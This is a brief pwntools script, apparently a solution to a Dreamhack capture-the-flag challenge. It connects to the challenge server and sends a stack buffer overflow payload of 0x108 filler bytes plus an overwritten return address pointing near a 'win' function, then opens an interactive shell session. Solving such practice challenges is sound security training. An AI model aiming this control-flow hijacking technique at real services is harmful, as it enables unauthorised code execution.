from pwn import *

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 11060
r = remote(HOST, PORT)

ret=0x40101a
win=0x4012fb
r.sendline(b'A'*0x108+p64(0x401303))

r.interactive()